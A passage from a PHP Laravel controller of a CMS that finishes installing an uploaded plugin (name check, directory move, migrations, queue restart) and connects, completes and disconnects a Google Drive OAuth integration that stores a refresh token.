            if (!\Leazycms\Web\Support\ArchiveGuard::isSafeName($pluginName)) {
                File::deleteDirectory($extractPath);

                return back()->with('danger', 'Nama plugin di plugin.json tidak valid.');
            }
            if (!File::isDirectory(resource_path('plugins'))) {
                File::makeDirectory(resource_path('plugins'), 0755, true);
            }

            $targetPath = resource_path('plugins/' . $pluginName);

            if (File::exists($targetPath)) {
                File::deleteDirectory($targetPath);
            }

            File::moveDirectory($extractedDirs[0], $targetPath);
            File::deleteDirectory($extractPath);

            // Run migration with explicit path for the newly installed plugin
            $pluginMigrationPath = $targetPath . '/migrations';
            if (File::isDirectory($pluginMigrationPath)) {
                \Illuminate\Support\Facades\Artisan::call('migrate', [
                    '--path' => $pluginMigrationPath,
                    '--realpath' => true,
                    '--force' => true,
                ]);
            }

            // Restart queue worker so it can autoload new plugin classes
            \Illuminate\Support\Facades\Artisan::call('queue:restart');

            return back()->with('success', 'Plugin berhasil diinstal.');
        }

        return back()->with('danger', 'Gagal mengekstrak file plugin.');
    }
    public function gdriveAuth()
    {
        admin_only();
        $clientId = get_option('google_drive_client_id');
        $clientSecret = get_option('google_drive_client_secret');

        if (!$clientId || !$clientSecret) {
            return back()->with('danger', 'Client ID dan Client Secret harus diisi dan disimpan terlebih dahulu sebelum Connect.');
        }

        $query = http_build_query([
            'client_id' => $clientId,
            'redirect_uri' => route('setting.gdrive.callback'),
            'response_type' => 'code',
            'scope' => 'https://www.googleapis.com/auth/drive.file',
            'access_type' => 'offline',
            'prompt' => 'consent',
        ]);

        return redirect()->away('https://accounts.google.com/o/oauth2/v2/auth?' . $query);
    }

    public function gdriveCallback(\Illuminate\Http\Request $request)
    {
        admin_only();
        $clientId = get_option('google_drive_client_id');
        $clientSecret = get_option('google_drive_client_secret');

        if (!$clientId || !$clientSecret) {
            return redirect()->route('setting')->with('danger', 'Kredensial tidak lengkap.');
        }

        if ($request->has('code')) {
            try {
                $response = \Illuminate\Support\Facades\Http::asForm()->post('https://oauth2.googleapis.com/token', [
                    'client_id' => $clientId,
                    'client_secret' => $clientSecret,
                    'code' => $request->code,
                    'redirect_uri' => route('setting.gdrive.callback'),
                    'grant_type' => 'authorization_code',
                ]);

                $token = $response->json();

                if (isset($token['refresh_token'])) {
                    // Save to options
                    \DB::table('options')->updateOrInsert(
                        ['name' => 'google_drive_refresh_token'],
                        ['value' => $token['refresh_token'], 'autoload' => 1]
                    );

                    if (config('modules.multisite_enabled')) {
                        \Illuminate\Support\Facades\Cache::forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
                        \Illuminate\Support\Facades\Cache::forget('tenant:' . tenant()->domain . ':options');
                    }

                    return redirect()->route('setting')->with('success', 'Google Drive berhasil terhubung!');
                } else {
                    return redirect()->route('setting')->with('danger', 'Gagal mendapatkan Refresh Token. Jika Anda pernah menyambungkan sebelumnya, hapus aplikasi ini di akun Google (Security > Third-party apps), lalu coba hubungkan ulang.');
                }
            } catch (\Exception $e) {
                return redirect()->route('setting')->with('danger', 'Gagal terhubung dengan Google Drive: ' . $e->getMessage());
            }
        }

        return redirect()->route('setting')->with('danger', 'Otorisasi dibatalkan atau gagal.');
    }

    public function gdriveDisconnect()
    {
        admin_only();
        \DB::table('options')->where('name', 'google_drive_refresh_token')->delete();
        if (config('modules.multisite_enabled')) {
            \Illuminate\Support\Facades\Cache::forget("tenant:master:" . parse_url(config('app.url'), PHP_URL_HOST) . ":options");
            \Illuminate\Support\Facades\Cache::forget('tenant:' . tenant()->domain . ':options');
        }
        return redirect()->route('setting')->with('success', 'Google Drive berhasil diputus (Disconnect).');
    }
}
